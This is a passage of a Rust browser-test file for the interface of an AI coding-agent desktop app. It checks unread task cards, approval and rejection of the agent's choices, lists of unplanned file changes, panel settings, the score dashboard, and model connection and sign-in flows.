fn a_finished_request_leaves_a_card_that_is_unread_until_opened() {
    let Some(result) = page(
        r##"
        await begin("raise the learning rate");
        emit("ibexx-event", {
          type: "model_response", text: "",
          tool_calls: [{ id: "c1", name: "edit_file", args: { path: "train.py", old: "0.1", new: "0.2" } }],
          usage: { input_tokens: 100, output_tokens: 10 },
        });
        emit("ibexx-event", { type: "tool_result", call_id: "c1", tool: "edit_file", ok: true, output: "", ms: 5 });
        emit("ibexx-event", { type: "model_response", text: "Raised it to 0.2. Next I would try momentum.", tool_calls: [], usage: { input_tokens: 120, output_tokens: 20 } });
        await tick();
        emit("ibexx-finished", { text: "Raised it to 0.2.", stop: "done", error: null, next: null });
        for (let n = 0; n < 4; n++) await tick();
        const count = document.getElementById("done-count").textContent;
        const card = document.querySelector("#done-list .card");
        const unread = card.classList.contains("unread");
        card.querySelector(".head").click();
        await tick();
        const opened = document.querySelector("#done-list .card");
        return {
          count, unread,
          title: opened.querySelector(".title").textContent,
          facts: [...opened.querySelectorAll(".facts dt, .facts dd")].map((node) => node.textContent),
          words: opened.querySelector(".words").textContent,
          after: document.getElementById("done-count").textContent,
          stillUnread: opened.classList.contains("unread"),
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["count"], "1");
    assert_eq!(result["unread"], true);
    assert_eq!(result["title"], "raise the learning rate");
    assert_eq!(result["facts"][0], "Changed");
    assert_eq!(result["facts"][1], "train.py");
    assert_eq!(result["words"], "Raised it to 0.2.");
    assert_eq!(result["after"], "");
    assert_eq!(result["stillUnread"], false);
}

#[test]
fn an_approved_choice_is_kept_with_the_session_and_is_there_when_it_is_opened_again() {
    let Some(result) = page(
        r##"
        const plan = { goal: "Train faster", steps: [
          { text: "Tune the batch", state: "done", ms: 0, decided: "Kept batch size 128" },
          { text: "Pick a store", state: "done", ms: 0, decided: "Used SQLite" },
          { text: "Write it up", state: "done", ms: 0, decided: "Left the docs for later" },
        ], behind: 0, finished: true };
        await begin("speed up training");
        emit("ibexx-status", plan);
        await tick();
        document.querySelector('#parts [data-part="choices"]').click();
        document.querySelector('#choice-list li [aria-label="Approve"]').click();
        await tick();
        const told = made("judge");
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
        await tick();
        // the session opened again, as after the app was closed: the engine hands back what was said
        replies.sessions = [{ name: "s1", first: "speed up training", last: null, ago: "3 h ago", current: false }];
        replies.open_session = { status: plan, unread: null,
          verdicts: { approved: ["Kept batch size 128"], rejected: ["Used SQLite"] },
          records: [{ seq: 1, ts_ms: 1000, type: "session_start", task: "speed up training", snapshot: null }] };
        await showSessions();
        document.querySelector("#p-sessions li").click();
        for (let n = 0; n < 8; n++) await tick();
        const rows = [...document.querySelectorAll("#choice-list li")].map((row) => [row.querySelector(".what").textContent, row.className]);
        return { told, rows };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["told"],
        serde_json::json!([{ "choice": "Kept batch size 128", "approved": true }])
    );
    // the tick was gone before: the page alone held it
    assert_eq!(
        result["rows"],
        serde_json::json!([
            ["Kept batch size 128", "approved"],
            ["Used SQLite", "rejected"],
            ["Left the docs for later", ""]
        ])
    );
}

#[test]
fn a_rejected_choice_tells_the_agent_what_to_do_instead() {
    let Some(result) = page(
        r##"
        await begin("speed up training");
        emit("ibexx-status", { goal: "Train faster", steps: [{ text: "Tune the batch", state: "doing", ms: 0, decided: "Kept batch size 128" }], behind: 0, finished: false });
        await tick();
        document.querySelector('#parts [data-part="choices"]').click();
        const row = document.querySelector("#choice-list li");
        row.querySelector('[aria-label="Reject"]').click();
        await tick();
        const box = document.querySelector("#choice-list input");
        box.value = "use 256";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        return { notes: made("note"), told: made("judge"), rejected: document.querySelector("#choice-list li").className };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["notes"],
        serde_json::json!([{ "text": "Do not keep this choice: \"Kept batch size 128\". Instead: use 256" }])
    );
    assert_eq!(
        result["told"],
        serde_json::json!([{ "choice": "Kept batch size 128", "approved": false }])
    );
    assert_eq!(result["rejected"], "rejected");
}

#[test]
fn an_assumption_corrected_in_place_is_kept_as_written_and_the_agent_is_told() {
    let Some(result) = page(
        r##"
        await begin("add csv export");
        emit("ibexx-status", { goal: "Add CSV export", steps: [{ text: "Format the columns", state: "doing", ms: 0, decided: "Dates as 2026-12-14" }], behind: 0, finished: false });
        await tick();
        document.querySelector('#parts [data-part="choices"]').click();
        // the line itself is clicked, and becomes a box holding its words
        document.querySelector("#choice-list .what").click();
        await tick();
        const box = document.querySelector("#choice-list input.fix");
        const held = box.value;
        box.value = "Dates as 14/12/2026";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        const row = document.querySelector("#choice-list li");
        return { held, notes: made("note"), told: made("judge"), row: [row.querySelector(".what").textContent, row.className], heading: document.querySelector('.pane[data-part="choices"] h2').textContent };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["held"], "Dates as 2026-12-14");
    assert_eq!(
        result["notes"],
        serde_json::json!([{ "text": "Change this assumption: \"Dates as 2026-12-14\". Make it: Dates as 14/12/2026" }])
    );
    assert_eq!(
        result["told"],
        serde_json::json!([{ "choice": "Dates as 2026-12-14", "approved": false }])
    );
    // it shows what it now is, settled
    assert_eq!(
        result["row"],
        serde_json::json!(["Dates as 14/12/2026", "approved"])
    );
    assert_eq!(result["heading"], "Assumptions");
}

#[test]
fn what_the_files_were_found_to_hold_is_listed_whether_or_not_anything_named_it() {
    let Some(result) = page(
        r##"
        // the folder's answer: two findings, then plain files changed
        replies.noticed = [
          { kind: "new package", thing: "papaparse", path: "package.json", plain: false },
          { kind: "stub left", thing: "exportPdf", path: "src/report.ts", plain: false },
          { kind: "changed", thing: "src/report.ts", path: "src/report.ts", plain: true },
          { kind: "new file", thing: "src/csv.ts", path: "src/csv.ts", plain: true },
        ];
        replies.changed_files = ["package.json", "src/csv.ts", "src/report.ts"];
        await begin("add csv export to src/report.ts");
        emit("ibexx-status", { goal: "Add CSV export", steps: [{ text: "Edit src/report.ts", state: "doing", ms: 0 }], behind: 0, finished: false });
        emit("ibexx-event", { type: "snapshot", id: "s1", label: "before" });
        emit("ibexx-event", {
          type: "model_response", text: "",
          tool_calls: [{ id: "c1", name: "write_file", args: { path: "src/csv.ts", content: "x" } }],
          usage: { input_tokens: 100, output_tokens: 10 },
        });
        emit("ibexx-event", { type: "tool_result", call_id: "c1", tool: "write_file", ok: true, output: "", ms: 5 });
        for (let n = 0; n < 6; n++) await tick();
        await refreshFiles();
        await tick();
        return {
          shown: !document.getElementById("unplanned-part").hidden,
          rows: [...document.querySelectorAll("#unplanned li")].map((row) => [row.querySelector(".kind").textContent, row.querySelector(".path").textContent]),
          heading: document.querySelector("#unplanned-part h2").textContent,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["shown"], true);
    assert_eq!(result["heading"], "Changes it didn't mention");
    // the findings stand whatever was said; of the plain files only the one nothing named
    assert_eq!(
        result["rows"],
        serde_json::json!([
            ["New package", "papaparse"],
            ["Unfinished", "exportPdf"],
            ["Created", "src/csv.ts"]
        ])
    );
}

#[test]
fn a_changed_file_nothing_named_is_listed_as_not_in_the_plan() {
    let Some(result) = page(
        r##"
        await begin("fix the parser in parse.py");
        emit("ibexx-status", { goal: "Fix the parser", steps: [{ text: "Edit parse.py", state: "doing", ms: 0 }], behind: 0, finished: false });
        emit("ibexx-event", {
          type: "model_response", text: "",
          tool_calls: [
            { id: "c1", name: "edit_file", args: { path: "parse.py", old: "a", new: "b" } },
            { id: "c2", name: "edit_file", args: { path: "data/loader.py", old: "a", new: "b" } },
          ],
          usage: { input_tokens: 100, output_tokens: 10 },
        });
        emit("ibexx-event", { type: "tool_result", call_id: "c1", tool: "edit_file", ok: true, output: "", ms: 5 });
        emit("ibexx-event", { type: "tool_result", call_id: "c2", tool: "edit_file", ok: true, output: "", ms: 5 });
        await tick();
        return {
          shown: !document.getElementById("unplanned-part").hidden,
          listed: [...document.querySelectorAll("#unplanned .path")].map((node) => node.textContent),
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["shown"], true);
    assert_eq!(result["listed"], serde_json::json!(["data/loader.py"]));
}

#[test]
fn a_helper_is_listed_under_agents_with_its_model_and_state() {
    let Some(result) = page(
        r##"
        await begin("where is the loader");
        emit("ibexx-event", {
          type: "model_response", text: "",
          tool_calls: [{ id: "h1", name: "consult", args: { task: "Find where the loader is defined" } }],
          usage: { input_tokens: 100, output_tokens: 10 },
        });
        emit("ibexx-event", { type: "tool_spent", call_id: "h1", tool: "consult", model: "claude-haiku-5-5", usage: { input_tokens: 1000, output_tokens: 100 }, searches: 0 });
        emit("ibexx-event", { type: "tool_result", call_id: "h1", tool: "consult", ok: true, output: "in data/loader.py", ms: 900 });
        await tick();
        const helper = document.querySelector("#agent-list li.helper");
        return { text: helper ? [helper.querySelector(".who"), ...helper.querySelectorAll(".meta span")].map((node) => node.textContent) : null };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["text"][0],
        "Helper: Find where the loader is defined"
    );
    assert_eq!(result["text"][1], "Haiku 5.5");
    assert_eq!(result["text"][2], "done");
}

#[test]
fn a_part_the_person_hides_stays_hidden_after_a_restart() {
    // what the person chose last time: done moved first, agents hidden
    let Some(result) = page_after(
        r#"localStorage.setItem("basecamp", JSON.stringify({ order: ["done", "now", "choices", "agents", "history"], hidden: ["agents", "now"] }));"#,
        r##"
        const order = [...document.querySelectorAll("#parts .part[data-part]")].map((button) => button.dataset.part);
        const hidden = [...document.querySelectorAll("#parts .part[data-part]")].filter((button) => button.hidden).map((button) => button.dataset.part);
        // a choice made now is kept for the next start
        document.getElementById("customize").click();
        await tick();
        document.querySelector('#customize-list [aria-label="Show Assumptions"]').click();
        document.querySelector('#customize-list [aria-label="Move Done down"]').click();
        const moved = [...document.querySelectorAll("#parts .part[data-part]")].map((button) => button.dataset.part);
        return { order, hidden, moved, nowLocked: document.querySelector('#customize-list [aria-label="Show Now"]').disabled, kept: JSON.parse(localStorage.getItem("basecamp")) };
        "##,
    ) else {
        return;
    };
    // a part added since the order was kept comes at its end
    assert_eq!(
        result["order"],
        serde_json::json!([
            "done",
            "now",
            "choices",
            "agents",
            "history",
            "dashboard",
            "map"
        ])
    );
    // now cannot be hidden, even by an old setting that says so
    assert_eq!(result["hidden"], serde_json::json!(["agents"]));
    assert_eq!(result["nowLocked"], true);
    assert_eq!(
        result["kept"]["hidden"],
        serde_json::json!(["agents", "choices"])
    );
    assert_eq!(
        result["moved"],
        serde_json::json!([
            "now",
            "done",
            "choices",
            "agents",
            "history",
            "dashboard",
            "map"
        ])
    );
    assert_eq!(result["kept"]["order"], result["moved"]);
}

#[test]
fn work_that_finishes_while_the_person_reads_further_up_is_said_in_one_line_not_by_moving_the_view()
{
    let Some(result) = page(
        r##"
        await begin("tune the batch size");
        const lines = Array.from({ length: 200 }, (_, n) => "line " + n).join("\n");
        emit("ibexx-event", { type: "model_response", text: lines, tool_calls: [], usage: { input_tokens: 10, output_tokens: 10 } });
        await tick();
        const transcript = document.getElementById("transcript");
        // the person scrolls up to read
        transcript.scrollTop = 0;
        transcript.dispatchEvent(new Event("scroll"));
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null });
        for (let n = 0; n < 4; n++) await tick();
        const line = document.getElementById("unread");
        const shown = !line.hidden;
        const text = document.getElementById("unread-text").textContent;
        const held = transcript.scrollTop;
        const unreadBefore = document.querySelector("#done-list .card").classList.contains("unread");
        document.getElementById("unread-open").click();
        await tick();
        return {
          shown, text, held, unreadBefore,
          goneAfterOpen: line.hidden,
          readAfterOpen: !document.querySelector("#done-list .card").classList.contains("unread"),
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["shown"], true);
    assert_eq!(
        result["text"],
        "Tune the batch size finished while this reply was unread"
    );
    assert_eq!(result["held"], 0, "the view moved while the person read");
    assert_eq!(result["unreadBefore"], true);
    assert_eq!(result["goneAfterOpen"], true);
    assert_eq!(result["readAfterOpen"], true);
}

#[test]
fn at_the_bottom_nothing_is_unread_and_scrolling_down_clears_the_line() {
    let Some(result) = page(
        r##"
        await begin("short one");
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null });
        for (let n = 0; n < 4; n++) await tick();
        const quiet = document.getElementById("unread").hidden;

        await begin("long one");
        const lines = Array.from({ length: 200 }, (_, n) => "line " + n).join("\n");
        emit("ibexx-event", { type: "model_response", text: lines, tool_calls: [], usage: { input_tokens: 10, output_tokens: 10 } });
        await tick();
        const transcript = document.getElementById("transcript");
        transcript.scrollTop = 0;
        transcript.dispatchEvent(new Event("scroll"));
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null });
        for (let n = 0; n < 4; n++) await tick();
        const raised = !document.getElementById("unread").hidden;
        // the person reads down to the end
        transcript.scrollTop = transcript.scrollHeight;
        transcript.dispatchEvent(new Event("scroll"));
        await tick();
        return { quiet, raised, cleared: document.getElementById("unread").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["quiet"], true, "the person saw it finish");
    assert_eq!(result["raised"], true);
    assert_eq!(result["cleared"], true);
}

/// A climb record as `ibexx climb` writes it: the start, attempts, and the end.
const CLIMB: &str = r#"[
  { "type": "start", "task": "raise the accuracy", "score_command": "python score.py", "holdout_command": "python score.py held",
    "goal": "max", "attempts": 4, "min_delta": 0, "hidden": [], "protected": [], "snapshot": "s0",
    "score": { "value": 0.8573, "runs": [0.8571, 0.8573, 0.8579], "ms": 9000 }, "holdout": { "value": 0.8512, "runs": [0.8512], "ms": 9000 }, "noise": 0.0008 },
  { "type": "attempt", "attempt": 1, "verdict": "kept", "reason": null, "score": { "value": 0.8854, "runs": [0.8854], "ms": 9000 },
    "holdout": { "value": 0.8801, "runs": [0.8801], "ms": 9000 }, "snapshot": "s1", "files_changed": 1, "tokens": 100, "tool_calls": 3, "agent_ms": 40000, "stop": "done", "session": null, "note": null },
  { "type": "attempt", "attempt": 2, "verdict": "rejected", "reason": null, "score": { "value": 0.8611, "runs": [0.8611], "ms": 9000 },
    "holdout": null, "snapshot": "s2", "files_changed": 1, "tokens": 100, "tool_calls": 3, "agent_ms": 40000, "stop": "done", "session": null, "note": null },
  { "type": "attempt", "attempt": 3, "verdict": "no_score", "reason": "no number", "score": null,
    "holdout": null, "snapshot": "s3", "files_changed": 1, "tokens": 100, "tool_calls": 3, "agent_ms": 40000, "stop": "done", "session": null, "note": null }
]"#;

#[test]
fn the_dashboard_shows_the_climb_in_this_folder_as_its_record_says() {
    let Some(result) = page(&format!(
        r##"
        replies.climb_record = {CLIMB};
        document.querySelector('#parts [data-part="dashboard"]').click();
        for (let n = 0; n < 4; n++) await tick();
        const rects = [...document.querySelectorAll("#climb-chart rect")];
        return {{
          asked: made("climb_record"),
          shown: !document.getElementById("climb-shown").hidden,
          kinds: rects.map((rect) => rect.getAttribute("class")),
          stub: Number(rects[3].getAttribute("height")),
          held: document.querySelectorAll("#climb-chart polyline.held").length,
          rows: [...document.querySelectorAll("#climb-rows dt, #climb-rows dd")].map((node) => node.textContent),
          tips: rects.map((rect) => rect.querySelector("title").textContent),
        }};
        "##
    )) else {
        return;
    };
    assert_eq!(
        result["asked"],
        serde_json::json!([{ "workspace": "C:/work" }])
    );
    assert_eq!(result["shown"], true);
    assert_eq!(
        result["kinds"],
        serde_json::json!(["start", "kept", "other", "other"])
    );
    assert!(
        result["stub"].as_f64().unwrap() <= 3.0,
        "an attempt with no score is a stub"
    );
    assert_eq!(result["held"], 1, "the held-out score is one dashed line");
    assert_eq!(
        result["rows"],
        serde_json::json!([
            "Best", "0.8854", "Kept", "1 of 3", "Noise", "0.0008", "Held-out", "0.8801", "Running",
            "3 of 4"
        ])
    );
    assert_eq!(result["tips"][3], "Attempt 3, no score: no score");
}

#[test]
fn with_no_climb_the_dashboard_says_so() {
    let Some(result) = page(
        r##"
        replies.climb_record = null;
        document.querySelector('#parts [data-part="dashboard"]').click();
        for (let n = 0; n < 4; n++) await tick();
        return { none: !document.getElementById("climb-none").hidden, chart: !document.getElementById("climb-shown").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["none"], true);
    assert_eq!(result["chart"], false);
}

/// A first run: no folder kept, no setup seen, nothing connected.
const FIRST_RUN: &str = r#"
window.keepHome = true;
localStorage.removeItem("folder");
window.linked = { anthropic: false };
replies.connected = () => window.linked.anthropic;
replies.connections = () => [
  { provider: "anthropic", connected: window.linked.anthropic, from: window.linked.anthropic ? "saved" : null, found: null, url: null,
    models: [["claude-opus-5-5", "Opus 5.5"], ["claude-sonnet-5-5", "Sonnet 5.5"], ["claude-haiku-5-5", "Haiku 5.5"], ["claude-fable-5-2", "Fable 5.2"]] },
  { provider: "chatgpt", connected: false, from: null, found: null, url: null, models: [] },
  { provider: "gemini", connected: false, from: null, found: null, url: null, models: [] },
  { provider: "other", connected: false, from: null, found: null, url: null, models: [] },
];
replies.connect = (args) => { window.linked.anthropic = true; return [["claude-opus-5-5", "Opus 5.5"], ["claude-haiku-5-5", "Haiku 5.5"]]; };
"#;

#[test]
fn a_first_run_asks_for_the_key_and_a_folder_on_the_home_screen_and_nothing_else() {
    let Some(result) = page_after(
        FIRST_RUN,
        r##"
        for (let n = 0; n < 8; n++) await tick();
        const shown = (id) => !document.getElementById(id).hidden;
        // the chat, and its message box, are not there before a folder is
        const chat = getComputedStyle(document.querySelector(".body")).display;
        const first = { home: document.body.classList.contains("at-home"), title: document.getElementById("home-title").textContent,
          key: shown("home-key"), going: shown("home-sessions-part"), recent: shown("home-recent"), card: shown("setup"), chat,
          model: document.getElementById("model-name").textContent,
          // the home screen is two columns across the window, the window's page itself untouched
          body: getComputedStyle(document.body).display, width: innerWidth,
          art: document.querySelector(".home-art").getBoundingClientRect().width, side: document.querySelector(".home-side").getBoundingClientRect().width };
        // the key, checked with the provider when Enter is pressed
        const field = document.getElementById("home-key-field");
        field.value = " sk-test ";
        press(field, "Enter");
        for (let n = 0; n < 10; n++) await tick();
        const keyed = { key: shown("home-key"), said: document.getElementById("home-said").textContent,
          model: document.getElementById("model").value, name: document.getElementById("model-name").textContent };
        // a folder from the system's picker, and the chat opens on it
        document.getElementById("home-open").click();
        for (let n = 0; n < 10; n++) await tick();
        return { first, connect: made("connect"), keyed, picker: made("dialog").length, folder: localStorage.getItem("folder"),
          home: document.body.classList.contains("at-home"), chat: getComputedStyle(document.querySelector(".body")).display };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["first"]["home"], true,
        "a first run opened on the chat"
    );
    assert_eq!(result["first"]["title"], "Welcome");
    assert_eq!(result["first"]["key"], true, "no key asked for");
    assert_eq!(
        result["first"]["going"], false,
        "a session to continue on a first run"
    );
    assert_eq!(result["first"]["recent"], false);
    assert_eq!(
        result["first"]["card"], false,
        "a card over the home screen"
    );
    assert_eq!(result["first"]["chat"], "none");
    assert_eq!(result["first"]["body"], "flex");
    let width = |name: &str| result["first"][name].as_f64().unwrap();
    assert!(
        (width("art") + width("side") - width("width")).abs() < 2.0 && width("side") > width("art"),
        "the home screen does not fill the window in two columns: {}",
        result["first"]
    );
    assert_eq!(
        result["first"]["model"], "Connect a model",
        "a model was shown as ready with no key to run it"
    );
    assert_eq!(
        result["connect"],
        serde_json::json!([{ "provider": "anthropic", "key": "sk-test", "url": null }])
    );
    assert_eq!(result["keyed"]["key"], false);
    assert_eq!(result["keyed"]["said"], "Key works · 2 models");
    assert_eq!(result["keyed"]["model"], "claude-opus-5-5");
    assert_eq!(result["keyed"]["name"], "Opus 5.5");
    assert_eq!(result["picker"], 1);
    assert_eq!(result["folder"], "C:/work");
    assert_eq!(result["home"], false);
    assert_ne!(result["chat"], "none");
}

#[test]
fn the_home_screen_lists_recent_sessions_of_every_folder_and_numbers_the_folders() {
    let before = r#"
window.keepHome = true;
localStorage.setItem("folders", JSON.stringify(["C:/work", "C:/old"]));
replies.connections = () => [{ provider: "anthropic", connected: true, from: "environment", found: "ANTHROPIC_API_KEY", url: null, models: [["claude-opus-5-5", "Opus 5.5"]] }];
replies.sessions = (args) => args.workspace === "C:/work"
  ? [{ name: "came", first: "someone else's", ago: "1h ago", last_ms: 900, ours: false }, { name: "s1", first: "fix the failing tests", ago: "2h ago", last_ms: 500, ours: true }]
  : [{ name: "s2", first: "write the notes", ago: "5m ago", last_ms: 990, ours: true }];
replies.is_folder = true;
replies.open_session = { status: null, unread: null, records: [
  { seq: 1, ts_ms: 1000, type: "session_start", task: "fix the failing tests", snapshot: null },
] };
"#;
    let Some(result) = page_after(
        before,
        r##"
        for (let n = 0; n < 10; n++) await tick();
        const shown = (id) => !document.getElementById(id).hidden;
        const first = { title: document.getElementById("home-title").textContent, key: shown("home-key"), model: shown("home-model"),
          sessions: [...document.querySelectorAll("#home-sessions .f")].map((one) => one.textContent),
          folders: [...document.querySelectorAll("#home-folders .f")].map((one) => one.textContent),
          keys: [...document.querySelectorAll("#home-folders kbd")].map((one) => one.textContent.slice(-1)) };
        // the latest session of all, from the second folder
        document.querySelector("#home-sessions button").click();
        for (let n = 0; n < 10; n++) await tick();
        const went = { opened: made("open_session"), home: document.body.classList.contains("at-home"), folder: localStorage.getItem("folder") };
        // and from home again, a folder by its number: the one just opened is first now, work second
        showHome();
        for (let n = 0; n < 6; n++) await tick();
        press(document, "2", /Mac/.test(navigator.userAgent) ? { metaKey: true } : { ctrlKey: true });
        for (let n = 0; n < 10; n++) await tick();
        return { first, went, folder: localStorage.getItem("folder"), home: document.body.classList.contains("at-home") };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["first"]["title"], "Welcome back");
    assert_eq!(
        result["first"]["key"], false,
        "a key in the environment was asked for again"
    );
    assert_eq!(
        result["first"]["model"], true,
        "the model in use was not shown"
    );
    assert_eq!(
        result["first"]["sessions"],
        serde_json::json!(["write the notes", "fix the failing tests"]),
        "sessions not in the order last worked in, or one that came with a folder was offered"
    );
    assert_eq!(
        result["first"]["folders"],
        serde_json::json!(["work", "old"])
    );
    assert_eq!(result["first"]["keys"], serde_json::json!(["1", "2"]));
    assert_eq!(
        result["went"]["opened"],
        serde_json::json!([{ "workspace": "C:/old", "name": "s2" }])
    );
    assert_eq!(result["went"]["home"], false);
    assert_eq!(result["went"]["folder"], "C:/old");
    assert_eq!(
        result["folder"], "C:/work",
        "the numbered key did not open its folder"
    );
    assert_eq!(result["home"], false);
}

#[test]
fn the_card_that_connects_a_model_leaves_the_window_bar_free_and_esc_closes_it() {
    let Some(result) = page(
        r##"
        replies.connections = () => [{ provider: "anthropic", connected: false, from: null, found: null, url: null, models: [] }];
        await loadConnections();
        const name = document.getElementById("model-name").textContent;
        const card = document.querySelector("#empty .glance-model")?.textContent;
        // with nothing connected, the model button opens the card
        document.getElementById("model-button").click();
        await tick();
        const bar = document.querySelector(".frame.top").getBoundingClientRect();
        const top = document.getElementById("setup").getBoundingClientRect().top;
        const atBar = document.querySelector(".frame.top").contains(document.elementFromPoint(bar.left + bar.width / 2, bar.top + bar.height / 2));
        const shown = !document.getElementById("setup").hidden;
        press(document, "Escape");
        await tick();
        return { name, onCard: card, shown, top, barBottom: bar.bottom, atBar, closed: document.getElementById("setup").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["name"], "Connect a model");
    assert_eq!(
        result["onCard"], "",
        "the new session's card named a model with no key"
    );
    assert_eq!(result["shown"], true);
    assert!(
        result["top"].as_f64().unwrap() >= result["barBottom"].as_f64().unwrap(),
        "the card covers the window's bar: {result}"
    );
    assert_eq!(
        result["atBar"], true,
        "the window's bar cannot be reached under the card"
    );
    assert_eq!(result["closed"], true);
}

#[test]
fn customize_sits_at_the_foot_of_basecamp_and_closes_when_left() {
    let Some(result) = page(
        r##"
        const button = document.getElementById("customize");
        const menu = document.getElementById("customize-menu");
        const place = { inParts: document.getElementById("parts").contains(button), inFoot: document.getElementById("camp-foot").contains(button) };
        // the button itself, at the right edge: the first to move when a scrollbar takes room
        const left = () => button.getBoundingClientRect().left;
        // basecamp just tall enough for what it holds: a list that took room in it would bring a scrollbar
        const panel = document.getElementById("panel");
        panel.style.height = `${panel.scrollHeight + 2}px`;
        panel.style.alignSelf = "flex-start";
        const before = left();
        button.click();
        await tick();
        // the button stays where it was
        const after = left();
        // a row moved is redrawn under the click: the list stays open
        document.querySelector('#customize-list [aria-label="Move Now down"]').click();
        await tick();
        const afterMove = !menu.hidden;
        // another part shown: the list goes
        document.querySelector('#parts [data-part="done"]').click();
        await tick();
        const afterPart = menu.hidden;
        button.click();
        await tick();
        document.getElementById("message").click();
        await tick();
        const afterElsewhere = menu.hidden;
        button.click();
        await tick();
        press(document, "Escape");
        await tick();
        return { place, before, after, afterMove, afterPart, afterElsewhere, afterEsc: menu.hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["place"]["inParts"], false);
    assert_eq!(result["place"]["inFoot"], true);
    assert_eq!(
        result["before"], result["after"],
        "opening customize moved its button"
    );
    assert_eq!(result["afterMove"], true, "moving a part closed the list");
    assert_eq!(
        result["afterPart"], true,
        "the list stayed open over another part"
    );
    assert_eq!(result["afterElsewhere"], true);
    assert_eq!(result["afterEsc"], true);
}

#[test]
fn chatgpt_sign_in_waits_for_the_browser_then_its_models_run_the_next_message() {
    let Some(result) = page(
        r##"
        let release;
        let signed = false;
        replies.sign_in_chatgpt = () => new Promise((done) => { release = () => { signed = true; done({ email: "me@example.com", models: [["gpt-5.5", "GPT-5.5"]] }); }; });
        replies.connections = () => [
          { provider: "anthropic", connected: true, from: "saved", found: null, url: null, models: [["claude-opus-5-5", "Opus 5.5"]] },
          { provider: "chatgpt", connected: signed, from: signed ? "me@example.com" : null, found: null, url: null, models: signed ? [["gpt-5.5", "GPT-5.5"]] : [] },
        ];
        // from the model menu: the one step
        document.getElementById("model-button").click();
        const connect = [...document.querySelectorAll("#model-menu .menu-item")].find((item) => item.textContent.includes("Connect a model"));
        connect.click();
        await tick();
        document.querySelector('.setup-row[data-provider="other"]').click();
        const other = { url: !document.getElementById("setup-url").hidden, key: document.getElementById("setup-key").placeholder };
        document.querySelector('.setup-row[data-provider="chatgpt"]').click();
        const asks = { key: document.getElementById("setup-key").hidden, signIn: !document.getElementById("setup-sign-in").hidden };
        document.getElementById("setup-sign-in").click();
        await tick();
        const waiting = document.getElementById("setup-said").textContent;
        emit("ibexx-sign-in", "https://auth.openai.com/api/accounts/authorize?x=1");
        const again = document.getElementById("setup-get").textContent;
        release();
        for (let n = 0; n < 8; n++) await tick();
        const said = document.getElementById("setup-said").textContent;
        document.getElementById("setup-next").click();
        for (let n = 0; n < 4; n++) await tick();
        const model = document.getElementById("model").value;
        const name = document.getElementById("model-name").textContent;
        document.getElementById("model-button").click();
        const rules = document.querySelectorAll("#model-menu .menu-rule").length;
        document.getElementById("model-button").click();
        await begin("hello");
        return { other, asks, waiting, again, said, model, name, rules, sent: made("send")[0]?.model, closed: document.getElementById("setup").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["other"]["url"], true);
    assert_eq!(result["other"]["key"], "API key");
    assert_eq!(result["asks"]["key"], true, "a sign-in asked for a key");
    assert_eq!(result["asks"]["signIn"], true);
    assert!(
        result["waiting"].as_str().unwrap().contains("browser"),
        "{}",
        result["waiting"]
    );
    assert_eq!(result["again"], "Open the page again");
    assert_eq!(result["said"], "Signed in as me@example.com · 1 model");
    assert_eq!(result["closed"], true);
    assert_eq!(result["model"], "chatgpt:gpt-5.5");
    assert_eq!(result["name"], "GPT-5.5");
    assert!(
        result["rules"].as_u64().unwrap() >= 2,
        "no rule between the providers' models"
    );
    assert_eq!(result["sent"], "chatgpt:gpt-5.5");
}

#[test]
fn a_new_session_card_shows_the_branch_the_changes_and_ways_to_start() {
    let Some(result) = page_after(
        r#"replies.glance = () => ({ branch: "main", more: 4, changed: [
             { path: "src/model.rs", added: 14, removed: 3, new: false },
             { path: "notes.md", added: null, removed: null, new: true } ] });"#,
        r##"
        for (let n = 0; n < 6; n++) await tick();
        const card = document.querySelector("#empty .glance");
        const tries = [...card.querySelectorAll(".try button")].map((button) => button.textContent);
        card.querySelector(".try button").click();
        const box = document.getElementById("message").value;
        // outside git: the folder, and the ways that need no changes
        replies.glance = null;
        resetConversation();
        for (let n = 0; n < 6; n++) await tick();
        const plain = document.querySelector("#empty .glance");
        const plainTries = plain.querySelectorAll(".try button").length;
        // no folder yet: one line
        folder = "";
        resetConversation();
        return { text: card.innerText, tries, box, sends: made("send").length, plainBranch: plain.querySelector(".branch") === null, plainTries,
          none: document.getElementById("empty").innerText.trim() };
        "##,
    ) else {
        return;
    };
    let text = result["text"].as_str().unwrap();
    for part in [
        "work",
        "main",
        "6 changed",
        "src/model.rs",
        "+14",
        "−3",
        "notes.md",
        "new",
        "and 4 more",
    ] {
        assert!(text.contains(part), "the card is missing {part}: {text}");
    }
    assert_eq!(result["tries"][0], "Review my 6 uncommitted changes");
    assert_eq!(result["box"], "Review my 6 uncommitted changes");
    assert_eq!(
        result["sends"], 0,
        "a way to start was sent without the person"
    );
    assert_eq!(result["plainBranch"], true);
    assert_eq!(result["plainTries"], 2);
    assert_eq!(result["none"], "Choose a folder as your workspace.");
}

/// The page under the window's own content policy, from tauri.conf.json,
/// served from one origin as the app serves its files, with every script a
/// file of its own as the policy wants. Runs `scenario` and hands back what
/// the policy blocked, with what the scenario returned.
fn under_policy(scenario: &str) -> Option<Value> {
    use std::io::{BufRead, BufReader, Write};
    let browser = browser()?;
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("app");
    let conf: Value =
        serde_json::from_str(&fs::read_to_string(root.join("src-tauri/tauri.conf.json")).unwrap())
            .unwrap();
    let policy = conf["app"]["security"]["csp"]
        .as_str()
        .expect("the window has a content policy")
        .to_string();
